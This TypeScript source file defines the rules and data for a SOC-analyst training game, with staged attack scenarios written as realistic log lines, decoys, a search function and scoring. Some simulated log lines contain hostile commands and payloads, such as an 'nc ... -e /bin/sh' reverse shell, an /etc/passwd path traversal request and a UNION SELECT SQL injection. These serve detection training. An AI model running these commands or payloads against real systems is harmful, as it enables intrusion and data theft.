/**
 * @file Signal Hunt rules: attack scenarios, background noise, decoys, shift scaling,
 * the response actions, search queries, and the upgrades offered between shifts.
 *
 * The game in one paragraph: you are a SOC (security operations center) analyst on the
 * night shift. Server logs stream past. Most lines are routine, but hidden among them
 * are attacks that play out in stages, the way real intrusions do. Flag the suspicious
 * lines, search the history to connect them, then pick the right response (block the
 * IP, isolate the host, disable the account, or reset the password) before the final
 * stage lands.
 *
 * Realism notes, so a reviewer can check them:
 * - Lines follow real formats: syslog (`host proc[pid]: message`), nginx access logs,
 *   Windows Security events (4624 logon, 4625 failed logon, 4662, 4720, 4740, 5145),
 *   Sysmon events (1 process create, 3 network connect, 10 process access, 11 file
 *   create, 22 DNS query), and Suricata IDS alerts.
 * - Every attack stage is tagged with its MITRE ATT&CK technique ID.
 * - Every "outside" IP comes from the ranges reserved for documentation (RFC 5737:
 *   192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24), so the game never prints an address
 *   that belongs to a real company. Attackers and harmless outside services share those
 *   ranges on purpose: you have to judge behavior, not the number.
 *
 * This file is data and pure functions only, so it can be unit tested. Randomness is
 * always passed in as `rng` (a function returning 0 to 1), never called directly.
 */

/** A random source returning a number in [0, 1), like Math.random. */
export type Rng = () => number;

/** The four responses an analyst can take on an incident. */
export type Action = "Block IP" | "Isolate host" | "Disable account" | "Reset password";
export const ACTIONS: readonly Action[] = ["Block IP", "Isolate host", "Disable account", "Reset password"];

/** Syslog style severity, lowest to highest. */
export type Severity = "info" | "notice" | "warn" | "high" | "crit";

/** Boxes on the dashboard's network map. Each attack stage happens on one of them. */
export type NodeId = "internet" | "fw" | "web" | "mail" | "bastion" | "dc" | "db" | "file" | "ws";

/** A log line template. Placeholders: {ip} {host} {user} {n} {lan} {port} {pid}. */
export interface LogTemplate {
  /** The machine that wrote the line. */
  host: string;
  /** The process or log channel, like `sshd[{pid}]` or `Security[4625]`. */
  proc: string;
  sev: Severity;
  msg: string;
}

/** One stage of an attack. */
export interface StageDef extends LogTemplate {
  /** Short kill chain label shown on the incident card once you flag this stage. */
  label: string;
  /** MITRE ATT&CK technique ID and name. */
  mitre: { id: string; name: string };
  /** Where the stage happens on the dashboard map. */
  node: NodeId;
  /** Lines this stage writes. A brute force fails a few times. Default 1. */
  repeat?: number;
}

export interface ScenarioDef {
  id: string;
  name: string;
  /** First shift this scenario can appear in. */
  unlock: number;
  /** The entity every line of the attack shares, which is what a pivot searches for. */
  source: "ip" | "host" | "user";
  /** Values that are fixed for this scenario (a brute force always hits bastion-01 as root). */
  fixed?: Partial<Pick<Context, "host" | "user">>;
  /** Responses that stop it. The first is the textbook answer. */
  stops: readonly Action[];
  /** Why the other responses fail, shown when someone picks one. */
  wrongWhy: string;
  /** Stages in order. The LAST stage is the impact: if it is logged, the attack succeeded. */
  stages: readonly StageDef[];
  /** Briefing tip: what this attack looks like in the logs. */
  tell: string;
  /** Field note after the incident: the real world defense. */
  defense: string;
}

/**
 * The attack library. Each scenario is a four stage kill chain written the way the logs
 * would really read. New ones unlock as the shifts go on.
 */
export const SCENARIOS: readonly ScenarioDef[] = [
  {
    id: "bruteforce",
    name: "SSH brute force",
    unlock: 1,
    source: "ip",
    fixed: { host: "bastion-01", user: "root" },
    stops: ["Block IP"],
    wrongWhy: "The attacker is outside, actively connected from one address. Cut that address off.",
    stages: [
      { label: "Guessing", mitre: { id: "T1110.001", name: "Password Guessing" }, node: "bastion", repeat: 3, host: "{host}", proc: "sshd[{pid}]", sev: "warn", msg: "Failed password for {user} from {ip} port {port} ssh2" },
      { label: "Access", mitre: { id: "T1078", name: "Valid Accounts" }, node: "bastion", host: "{host}", proc: "sshd[{pid}]", sev: "info", msg: "Accepted password for {user} from {ip} port {port} ssh2" },
      { label: "Backdoor account", mitre: { id: "T1136.001", name: "Create Account: Local" }, node: "bastion", host: "{host}", proc: "useradd[{pid}]", sev: "notice", msg: "new user: name=svc-backup2, UID=0, GID=0, home=/home/svc-backup2 (session from {ip})" },
      { label: "Exfiltration", mitre: { id: "T1041", name: "Exfiltration Over C2 Channel" }, node: "db", host: "fw-01", proc: "netflow[{pid}]", sev: "high", msg: "db-01:5432 -> {ip}:443 tcp bytes=2.4G duration=212s" },
    ],
    tell: "Many failed logins from one address, then a success, then a new account with UID=0 (root powers).",
    defense: "Use SSH keys instead of passwords, add MFA, and lock out repeated failures.",
  },
  {
    id: "webexploit",
    name: "Scan and web exploit",
    unlock: 1,
    source: "ip",
    fixed: { host: "web-01", user: "www-data" },
    stops: ["Block IP"],
    wrongWhy: "The attack is coming in from outside through the website. Block the attacker's address.",
    stages: [
      { label: "Scanning", mitre: { id: "T1595.002", name: "Vulnerability Scanning" }, node: "fw", host: "ids-01", proc: "suricata[{pid}]", sev: "warn", msg: "[1:2024364:4] ET SCAN Possible Nmap User-Agent Observed {TCP} {ip}:{port} -> 10.0.1.10:80" },
      { label: "Path traversal", mitre: { id: "T1190", name: "Exploit Public-Facing Application" }, node: "web", host: "{host}", proc: "nginx", sev: "info", msg: '{ip} - - "GET /download?file=../../../../etc/passwd HTTP/1.1" 200 2817 "curl/8.4.0"' },
      { label: "Web shell", mitre: { id: "T1505.003", name: "Server Software Component: Web Shell" }, node: "web", host: "{host}", proc: "nginx", sev: "info", msg: '{ip} - - "POST /uploads/avatar.php HTTP/1.1" 201 512 "curl/8.4.0"' },
      { label: "Reverse shell", mitre: { id: "T1059.004", name: "Unix Shell" }, node: "web", host: "{host}", proc: "auditd[{pid}]", sev: "crit", msg: 'type=EXECVE uid={user} a0="sh" a1="-c" a2="nc {ip} 4444 -e /bin/sh"' },
    ],
    tell: "An IDS scan alert, then strange web requests (../ in a path, a .php upload) from the same address.",
    defense: "Validate file paths, never let uploads run as code, and alert on scans.",
  },
  {
    id: "phishing",
    name: "Phishing to ransomware",
    unlock: 2,
    source: "host",
    stops: ["Isolate host"],
    wrongWhy: "The malware is already running on the workstation. Cut that machine off the network.",
    stages: [
      { label: "Phish delivered", mitre: { id: "T1566.001", name: "Spearphishing Attachment" }, node: "mail", host: "mail-01", proc: "postfix/smtpd[{pid}]", sev: "info", msg: "from=<billing@paypa1-billing.com> to=<{user}@corp.local> attach=invoice_{n}.docm (opened on {host})" },
      { label: "Macro runs PowerShell", mitre: { id: "T1059.001", name: "PowerShell" }, node: "ws", host: "{host}", proc: "Sysmon[1]", sev: "notice", msg: "ProcessCreate Parent=WINWORD.EXE Image=powershell.exe Cmd='-nop -w hidden -enc JABzAD0A' User=CORP\\{user}" },
      { label: "C2 beacon", mitre: { id: "T1071", name: "Application Layer Protocol" }, node: "ws", host: "{host}", proc: "Sysmon[22]", sev: "info", msg: "DnsQuery Name=x7f3a9.dyn-update.net Image=powershell.exe (domain age: 2 days)" },
      { label: "Encryption", mitre: { id: "T1486", name: "Data Encrypted for Impact" }, node: "ws", host: "{host}", proc: "Sysmon[11]", sev: "crit", msg: "FileCreate 3,812 files renamed *.locked by svchost32.exe User=CORP\\{user}" },
    ],
    tell: "An Office document that launches PowerShell. Documents should never run code.",
    defense: "Block macros in files from the internet, train people to report phish, and isolate infected machines fast.",
  },
  {
    id: "sqli",
    name: "SQL injection",
    unlock: 2,
    source: "ip",
    fixed: { host: "web-01", user: "svc-web" },
    stops: ["Block IP"],
    wrongWhy: "The database is being drained through the website by an outside address. Block it.",
    stages: [
      { label: "Probing", mitre: { id: "T1595.002", name: "Vulnerability Scanning" }, node: "web", host: "{host}", proc: "nginx", sev: "warn", msg: '{ip} - - "GET /search?q=shoes%27 HTTP/1.1" 500 312 "sqlmap/1.8"' },
      { label: "Injection", mitre: { id: "T1190", name: "Exploit Public-Facing Application" }, node: "web", host: "{host}", proc: "nginx", sev: "info", msg: '{ip} - - "GET /search?q=%27+UNION+SELECT+email,hash+FROM+users-- HTTP/1.1" 200 48211' },
      { label: "Dumping", mitre: { id: "T1213", name: "Data from Information Repositories" }, node: "db", host: "db-01", proc: "postgres[{pid}]", sev: "notice", msg: "LOG: duration: 4210 ms user={user} statement: SELECT email,hash FROM users (rows={n}214)" },
      { label: "Exfiltration", mitre: { id: "T1041", name: "Exfiltration Over C2 Channel" }, node: "fw", host: "fw-01", proc: "netflow[{pid}]", sev: "high", msg: "web-01:443 -> {ip}:443 tcp bytes=860M duration=95s" },
    ],
    tell: "Quotes (%27) and SQL keywords like UNION SELECT inside a web request.",
    defense: "Use parameterized queries, never build SQL from user input, and hide raw database errors.",
  },
  {
    id: "insider",
    name: "Insider data theft",
    unlock: 3,
    source: "user",
    stops: ["Disable account"],
    wrongWhy: "This is a trusted employee using their own access. Disable the account.",
    stages: [
      { label: "Bulk access", mitre: { id: "T1039", name: "Data from Network Shared Drive" }, node: "file", host: "file-01", proc: "Security[5145]", sev: "info", msg: "Share access: Account={user} Share=\\\\file-01\\finance$\\payroll ({n} files in 3 min)" },
      { label: "Archiving", mitre: { id: "T1560.001", name: "Archive via Utility" }, node: "ws", host: "{host}", proc: "Sysmon[1]", sev: "info", msg: "ProcessCreate Image=7z.exe Cmd='a payroll_export.zip \\\\file-01\\finance$\\payroll' User=CORP\\{user}" },
      { label: "Staging", mitre: { id: "T1074.001", name: "Local Data Staging" }, node: "ws", host: "{host}", proc: "Sysmon[11]", sev: "notice", msg: "FileCreate C:\\Temp\\.cache\\payroll_export.zip (3.1 GB) User=CORP\\{user}" },
      { label: "USB theft", mitre: { id: "T1052.001", name: "Exfiltration over USB" }, node: "ws", host: "{host}", proc: "DLP[{pid}]", sev: "crit", msg: "payroll_export.zip (3.1 GB) copied to removable drive E:\\ by {user}" },
    ],
    tell: "A normal account suddenly touching far more data than usual, then zipping it up.",
    defense: "Least privilege, data loss prevention, and alerts on unusual bulk access.",
  },
  {
    id: "takeover",
    name: "Account takeover",
    unlock: 3,
    source: "user",
    stops: ["Disable account"],
    wrongWhy: "A password reset does not remove the MFA device they registered or their live session. Disable the account.",
    stages: [
      { label: "Impossible travel", mitre: { id: "T1078.004", name: "Valid Accounts: Cloud Accounts" }, node: "dc", host: "sso-01", proc: "signin[{pid}]", sev: "notice", msg: "Success user={user} ip={ip} geo=Lagos,NG (previous: Boston,US 12 min ago)" },
      { label: "MFA device added", mitre: { id: "T1098.005", name: "Device Registration" }, node: "dc", host: "sso-01", proc: "audit[{pid}]", sev: "info", msg: "user={user} registered new authenticator 'Pixel 8' ip={ip}" },
      { label: "Inbox rule", mitre: { id: "T1564.008", name: "Email Hiding Rules" }, node: "mail", host: "mail-01", proc: "audit[{pid}]", sev: "info", msg: "New-InboxRule user={user} if subject~'invoice' then forward-external, delete" },
      { label: "Fraud email", mitre: { id: "T1534", name: "Internal Spearphishing" }, node: "mail", host: "mail-01", proc: "postfix/smtpd[{pid}]", sev: "high", msg: "from=<{user}@corp.local> to=<finance@corp.local> subject='URGENT: wire $48,500 today'" },
    ],
    tell: "One account signing in from two places no one could travel between.",
    defense: "Flag impossible travel, use phishing resistant MFA, and review new inbox rules.",
  },
  {
    id: "worm",
    name: "Worm outbreak",
    unlock: 4,
    source: "host",
    stops: ["Isolate host"],
    wrongWhy: "The worm spreads machine to machine inside the network. Isolate patient zero.",
    stages: [
      { label: "Masquerading", mitre: { id: "T1036.005", name: "Match Legitimate Name or Location" }, node: "ws", host: "{host}", proc: "Sysmon[1]", sev: "notice", msg: "ProcessCreate Image=C:\\Users\\Public\\svch0st.exe Signed=false User=CORP\\{user}" },
      { label: "SMB spreading", mitre: { id: "T1021.002", name: "SMB/Windows Admin Shares" }, node: "ws", host: "{host}", proc: "Sysmon[3]", sev: "warn", msg: "NetworkConnect Image=svch0st.exe -> 214 hosts tcp/445 in 20s" },
      { label: "Credential dumping", mitre: { id: "T1003.001", name: "LSASS Memory" }, node: "dc", host: "{host}", proc: "Sysmon[10]", sev: "notice", msg: "ProcessAccess Source=svch0st.exe Target=lsass.exe GrantedAccess=0x1010" },
      { label: "Outbreak", mitre: { id: "T1570", name: "Lateral Tool Transfer" }, node: "file", host: "edr-01", proc: "edr[{pid}]", sev: "crit", msg: "svch0st.exe first seen on {host}, now running on 37 hosts" },
    ],
    tell: "A misspelled system process (svch0st, with a zero), then one machine talking to everyone.",
    defense: "Patch quickly, segment the network, and block SMB between workstations.",
  },
  {
    id: "spray",
    name: "Password spray",
    unlock: 4,
    source: "user",
    stops: ["Reset password", "Disable account"],
    wrongWhy: "They already hold a working password and can sign in from anywhere. Kill the credential.",
    stages: [
      { label: "Spraying", mitre: { id: "T1110.003", name: "Password Spraying" }, node: "dc", host: "dc-01", proc: "Security[4625]", sev: "warn", repeat: 2, msg: "Logon failure for 46 accounts in 60s Source={ip} SubStatus=0xC000006A (bad password)" },
      { label: "Access", mitre: { id: "T1078.002", name: "Valid Accounts: Domain Accounts" }, node: "dc", host: "dc-01", proc: "Security[4624]", sev: "info", msg: "An account logged on. Account={user} LogonType=3 Source={ip}" },
      { label: "Discovery", mitre: { id: "T1087.002", name: "Account Discovery: Domain Account" }, node: "dc", host: "dc-01", proc: "Security[4662]", sev: "info", msg: "Account={user} read 1,820 directory objects over LDAP" },
      { label: "Collection", mitre: { id: "T1039", name: "Data from Network Shared Drive" }, node: "file", host: "file-01", proc: "Security[5145]", sev: "high", msg: "Share access: Account={user} Share=\\\\file-01\\hr$ ({n} files copied)" },
    ],
    tell: "Failed logons across many accounts at once (one password, many users), then one success.",
    defense: "Ban common passwords, require MFA, and alert on failures spread across many accounts.",
  },
];

/**
 * Decoys: lines that LOOK suspicious but are normal. Flagging one costs you, and the
 * note explains why it was fine. Learning what normal looks like is half of the job.
 */
export interface DecoyDef extends LogTemplate {
  /** Entity for search and pivot. */
  src: string;
  why: string;
}

export const DECOYS: readonly DecoyDef[] = [
  { host: "bastion-01", proc: "sshd[{pid}]", sev: "warn", src: "{lan}", msg: "Failed password for {user} from {lan} port {port} ssh2", why: "One failed login, from inside, by a real user, is usually a typo." },
  { host: "backup-02", proc: "rsync[{pid}]", sev: "notice", src: "backup-02", msg: "sent 42.1G bytes to backup-02.corp::nightly (scheduled job)", why: "Large, scheduled transfers to an internal backup server are normal." },
  { host: "ids-01", proc: "suricata[{pid}]", sev: "warn", src: "{lan}", msg: "[1:2013028:7] ET POLICY curl User-Agent Outbound {TCP} {lan}:{port} -> 192.0.2.80:443", why: "A policy alert, not an attack. Admins and build servers use curl all day." },
  { host: "{host}", proc: "Sysmon[1]", sev: "notice", src: "{host}", msg: "ProcessCreate Image=powershell.exe Cmd='Get-Service' User=CORP\\it-admin Signed=true", why: "Admins run signed PowerShell every day. Context matters." },
  { host: "dc-01", proc: "Security[4740]", sev: "warn", src: "{user}", msg: "A user account was locked out. Account={user} (password changed 2 hours ago)", why: "One lockout right after a password change is an ordinary helpdesk ticket." },
  { host: "dc-01", proc: "Security[4720]", sev: "notice", src: "hr-onboard", msg: "A user account was created. Account=n.new By=svc-hr-onboard", why: "HR's onboarding service creates accounts for new hires every week." },
  { host: "fw-01", proc: "kernel", sev: "warn", src: "10.0.0.5", msg: "[UFW BLOCK] SRC=10.0.0.5 DST=10.0.1.0/24 ports=1-1024 (it-scanner, weekly scan)", why: "IT runs authorized vulnerability scans on a schedule." },
  { host: "web-01", proc: "nginx", sev: "info", src: "{ip}", msg: '{ip} - - "GET /robots.txt HTTP/1.1" 404 153 "Googlebot/2.1"', why: "Search engine crawlers ask for robots.txt all day long." },
  { host: "{host}", proc: "Kernel-PnP[400]", sev: "notice", src: "{host}", msg: "USB device connected: HID Keyboard (Logitech K120) User=CORP\\{user}", why: "Not every USB device is storage. That one is a keyboard." },
];

/** Routine background traffic. The haystack. */
export const NOISE: readonly (LogTemplate & { src: string })[] = [
  { host: "web-01", proc: "nginx", sev: "info", src: "{ip}", msg: '{ip} - - "GET / HTTP/1.1" 200 5120 "Mozilla/5.0"' },
  { host: "web-01", proc: "nginx", sev: "info", src: "{ip}", msg: '{ip} - - "GET /assets/app.js HTTP/1.1" 304 0 "Mozilla/5.0"' },
  { host: "web-01", proc: "nginx", sev: "info", src: "10.0.1.5", msg: '10.0.1.5 - - "GET /healthz HTTP/1.1" 200 2 "kube-probe/1.30"' },
  { host: "srv-01", proc: "CRON[{pid}]", sev: "info", src: "srv-01", msg: "(root) CMD (/usr/sbin/logrotate /etc/logrotate.conf)" },
  { host: "srv-02", proc: "systemd[1]", sev: "info", src: "srv-02", msg: "Started apt-daily.service - Daily apt download activities." },
  { host: "dc-01", proc: "Security[4624]", sev: "info", src: "{user}", msg: "An account logged on. Account={user} LogonType=2 Source={lan}" },
  { host: "dc-01", proc: "Security[4634]", sev: "info", src: "{user}", msg: "An account was logged off. Account={user}" },
  { host: "{host}", proc: "Sysmon[1]", sev: "info", src: "{host}", msg: "ProcessCreate Image=chrome.exe User=CORP\\{user}" },
  { host: "{host}", proc: "Sysmon[22]", sev: "info", src: "{host}", msg: "DnsQuery Name=outlook.office.com Image=OUTLOOK.EXE" },
  { host: "dhcp-01", proc: "dhcpd[{pid}]", sev: "info", src: "{host}", msg: "DHCPACK on {lan} to {host}" },
  { host: "mail-01", proc: "postfix/smtpd[{pid}]", sev: "info", src: "{user}", msg: "from=<hr@corp.local> to=<{user}@corp.local> subject='Team lunch Friday?'" },
  { host: "db-01", proc: "postgres[{pid}]", sev: "info", src: "db-01", msg: "LOG: checkpoint complete: wrote 214 buffers (1.3%)" },
  { host: "srv-01", proc: "chronyd[{pid}]", sev: "info", src: "srv-01", msg: "Selected source 10.0.0.2 (time.corp.local)" },
  { host: "vpn-01", proc: "openvpn[{pid}]", sev: "info", src: "{user}", msg: "{user}/{ip}:{port} Peer Connection Initiated" },
  { host: "fw-01", proc: "kernel", sev: "info", src: "{lan}", msg: "[UFW ALLOW] SRC={lan} DST=192.0.2.80 PROTO=TCP DPT=443" },
  { host: "fw-01", proc: "kernel", sev: "warn", src: "{ip}", msg: "[UFW BLOCK] SRC={ip} DST=10.0.1.10 PROTO=TCP DPT=23" },
  { host: "print-01", proc: "spooler[{pid}]", sev: "info", src: "{user}", msg: "Job 42 from {user} printed on floor2-printer (3 pages)" },
  { host: "{host}", proc: "Defender[{pid}]", sev: "info", src: "{host}", msg: "Security intelligence updated to version 1.421.{port}" },
];

const USERS = ["j.doe", "a.kim", "m.lee", "r.patel", "s.ortiz", "t.nguyen", "c.brooks", "d.walsh"];
const DOC_RANGES = ["192.0.2.", "198.51.100.", "203.0.113."];

/** Picks one element of a list with the given random source. */
export const pickWith = <T>(rng: Rng, list: readonly T[]): T => list[Math.floor(rng() * list.length)]!;

/** An integer in [min, max], inclusive. */
export const intIn = (rng: Rng, min: number, max: number) => min + Math.floor(rng() * (max - min + 1));

/**
 * The values that fill a line's placeholders. ip, host, user, and n stay fixed for an
 * incident's whole life; lan, port, and pid are rolled fresh for each line, since they
 * are just texture.
 */
export interface Context {
  ip: string;
  host: string;
  user: string;
  n: number;
  lan: string;
  port: number;
  pid: number;
}

/** Rolls a fresh context: an outside address, a workstation, a user, and texture values. */
export function rollContext(rng: Rng): Context {
  return {
    ip: pickWith(rng, DOC_RANGES) + intIn(rng, 2, 254),
    host: `WS-${intIn(rng, 101, 260)}`,
    user: pickWith(rng, USERS),
    n: intIn(rng, 180, 940),
    ...lineValues(rng),
  };
}

/** Per-line texture: an internal address, a port, and a process id. */
export function lineValues(rng: Rng): Pick<Context, "lan" | "port" | "pid"> {
  return { lan: `10.0.${intIn(rng, 1, 9)}.${intIn(rng, 10, 250)}`, port: intIn(rng, 40000, 65000), pid: intIn(rng, 1100, 48000) };
}

/**
 * Fills a template's {placeholders} from the context. Unknown names are left as they
 * are, which is what lets Suricata's literal `{TCP}` pass through untouched.
 */
export function fill(template: string, ctx: Context): string {
  return template.replace(/\{(\w+)\}/g, (whole, key: string) => (key in ctx ? String(ctx[key as keyof Context]) : whole));
}

/* -------------------------------------------------------------------------- */
/*                                   Search                                   */
/* -------------------------------------------------------------------------- */

/** What the search bar can match against. */
export interface Searchable {
  host: string;
  proc: string;
  sev: Severity;
  msg: string;
  src: string;
}

/**
 * A tiny SIEM query language. Terms are separated by spaces and ALL must match
 * (an implicit AND, like Splunk). Case is ignored.
 *   host:web-01   the line's host contains "web-01"
 *   sev:warn      the line's severity is exactly "warn"
 *   src:a.kim     the line's source entity contains "a.kim"
 *   anything      appears anywhere in the line
 * Pseudocode: split the query into terms -> for each term, test the field it names (or
 * the whole line) -> the line matches only if every term matched.
 */
export function matchesQuery(line: Searchable, query: string): boolean {
  const terms = query.toLowerCase().split(/\s+/).filter(Boolean);
  if (terms.length === 0) return true;
  const whole = `${line.host} ${line.proc} ${line.sev} ${line.msg} ${line.src}`.toLowerCase();
  return terms.every((term) => {
    const colon = term.indexOf(":");
    const field = colon > 0 ? term.slice(0, colon) : "";
    const value = term.slice(colon + 1);
    if (field === "host") return line.host.toLowerCase().includes(value);
    if (field === "sev") return line.sev === value;
    if (field === "src") return line.src.toLowerCase().includes(value);
    return whole.includes(term);
  });
}

/* -------------------------------------------------------------------------- */
/*                                   Shifts                                   */
/* -------------------------------------------------------------------------- */

/** Upgrades the player has bought. Counts stack; booleans are one time picks. */
export interface Mods {
  /** Each coffee slows the feed by 12 percent. */
  coffee: number;
  /** Containment needs one flagged stage instead of two. */
  playbook: boolean;
  /** Most attacker addresses are pre-marked in the feed. */
  intel: boolean;
  /** False positives cost half and you get more of them before trust drops. */
  triage: boolean;
  /** The feed keeps four more lines on screen. */
  retention: boolean;
}

export const NO_MODS: Mods = { coffee: 0, playbook: false, intel: false, triage: false, retention: false };

export interface ShiftConfig {
  /** Incidents that will happen this shift. */
  incidents: number;
  /** Most incidents running at the same time. */
  concurrent: number;
  /** New log lines per second. */
  rate: number;
  /** Seconds between an incident's stages. */
  stageGap: number;
  /** Chance that a background line is a decoy instead of plain noise. */
  decoyChance: number;
  /** Scenarios that can appear. */
  pool: readonly ScenarioDef[];
}

/**
 * How hard a shift is. Everything ramps smoothly, with caps so late shifts stay fair.
 *
 * Pseudocode:
 *   incidents   = shift + 2, at most 9
 *   concurrent  = 1 + shift / 2 (rounded down), at most 3
 *   rate        = 1.3 lines per second, + 0.18 each shift, at most 3.2, slowed by coffee
 *   stage gap   = 6.5 seconds, 7 percent shorter each shift, never under 55 percent
 *   decoys      = none on shift 1, then 10 percent rising to 22 percent
 *   pool        = every scenario whose unlock shift has been reached
 */
export function shiftConfig(shift: number, mods: Mods = NO_MODS): ShiftConfig {
  return {
    incidents: Math.min(shift + 2, 9),
    concurrent: Math.min(1 + Math.floor(shift / 2), 3),
    rate: Math.min(1.3 + 0.18 * (shift - 1), 3.2) * 0.88 ** mods.coffee,
    stageGap: 6.5 * Math.max(0.55, 1 - 0.07 * (shift - 1)),
    decoyChance: shift < 2 ? 0 : Math.min(0.1 + 0.03 * (shift - 2), 0.22),
    pool: SCENARIOS.filter((s) => s.unlock <= shift),
  };
}

/** Scenarios that first appear on this shift, for the briefing screen. */
export const newThreats = (shift: number) => SCENARIOS.filter((s) => s.unlock === shift);

/* -------------------------------------------------------------------------- */
/*                                  Scoring                                   */
/* -------------------------------------------------------------------------- */

/** Points for a correct flag. Grows with the combo, capped so it cannot run away. */
export const flagPoints = (combo: number) => 50 + 10 * Math.min(combo, 10);

/** Points lost for a false positive. */
export const falsePositiveCost = (mods: Mods) => (mods.triage ? 40 : 80);

/** Points lost for picking a response that does not stop the attack. */
export const WRONG_RESPONSE_COST = 120;

/** False positives in one shift before the team stops trusting you (costs 1 integrity). */
export const trustLimit = (mods: Mods) => (mods.triage ? 6 : 4);

/** Flagged stages needed before an incident can be responded to. */
export const evidenceNeeded = (mods: Mods) => (mods.playbook ? 1 : 2);

/**
 * Points for containing an incident. Stopping it early is worth far more.
 * Pseudocode: (200 + 150 for every stage that never got to run) x a small shift bonus.
 */
export const containPoints = (stagesLeft: number, shift: number) => Math.round((200 + 150 * stagesLeft) * (1 + 0.1 * (shift - 1)));

/** Bonus for finishing a shift without a single breach. */
export const cleanShiftBonus = (shift: number) => 250 * shift;

/** Most integrity a player can hold. */
export const MAX_INTEGRITY = 5;

/**
 * Overall threat on a 0 to 1 scale, for the dashboard gauge.
 * Pseudocode: the furthest along any active attack has got (stages started / stages),
 * plus a little for each extra attack running at the same time.
 */
export function threatLevel(progress: readonly number[]): number {
  if (progress.length === 0) return 0;
  return Math.min(1, Math.max(...progress) + 0.12 * (progress.length - 1));
}

/** The gauge's label for a threat level, like a real SOC's posture board. */
export const THREAT_LABELS = ["Low", "Guarded", "Elevated", "High", "Severe"] as const;
export const threatLabel = (level: number) => THREAT_LABELS[Math.min(4, Math.floor(level * 5))]!;

/* -------------------------------------------------------------------------- */
/*                                  Upgrades                                  */
/* -------------------------------------------------------------------------- */

export type UpgradeId = "coffee" | "playbook" | "intel" | "triage" | "retention" | "freeze" | "analyst";

export interface UpgradeDef {
  id: UpgradeId;
  name: string;
  text: string;
}

export const UPGRADES: Record<UpgradeId, UpgradeDef> = {
  coffee: { id: "coffee", name: "Fresh coffee", text: "The feed scrolls 12 percent slower. Stacks." },
  playbook: { id: "playbook", name: "Incident playbook", text: "Respond with one flagged stage instead of two." },
  intel: { id: "intel", name: "Threat intel feed", text: "Most known attacker addresses get a marker in the feed." },
  triage: { id: "triage", name: "Triage training", text: "False positives cost half, and trust holds longer." },
  retention: { id: "retention", name: "Bigger monitor", text: "Four more log lines stay on screen." },
  freeze: { id: "freeze", name: "Packet capture", text: "+2 Freeze charges. Freeze holds the feed for 5 seconds." },
  analyst: { id: "analyst", name: "Backup analyst", text: "+1 integrity (up to 5)." },
};

/**
 * Up to three different upgrades to choose from after a shift. One time picks you
 * already own are left out; stackable ones (coffee, freeze, analyst) can always return.
 * Pseudocode: list what is still available -> shuffle it (Fisher-Yates) -> take three.
 */
export function offerUpgrades(rng: Rng, mods: Mods, integrity: number): UpgradeDef[] {
  const available = (Object.keys(UPGRADES) as UpgradeId[]).filter((id) => {
    if (id === "playbook" || id === "intel" || id === "triage" || id === "retention") return !mods[id];
    if (id === "analyst") return integrity < MAX_INTEGRITY;
    return true;
  });
  for (let i = available.length - 1; i > 0; i--) {
    const j = Math.floor(rng() * (i + 1));
    [available[i], available[j]] = [available[j]!, available[i]!];
  }
  return available.slice(0, 3).map((id) => UPGRADES[id]);
}

/** One game second is seven seconds on the log clock, so the night visibly passes. */
export const LOG_SECONDS_PER_SECOND = 7;

/** Turns simulation seconds into a log timestamp. The shift starts at 22:00. */
export function logClock(seconds: number): string {
  const total = 22 * 3600 + Math.floor(seconds * LOG_SECONDS_PER_SECOND);
  const h = Math.floor(total / 3600) % 24;
  const m = Math.floor(total / 60) % 60;
  const s = total % 60;
  return [h, m, s].map((v) => String(v).padStart(2, "0")).join(":");
}

/** A duration in simulation seconds, shown in log time as "1m 39s". */
export function logDuration(seconds: number): string {
  const total = Math.round(seconds * LOG_SECONDS_PER_SECOND);
  return total >= 60 ? `${Math.floor(total / 60)}m ${String(total % 60).padStart(2, "0")}s` : `${total}s`;
}
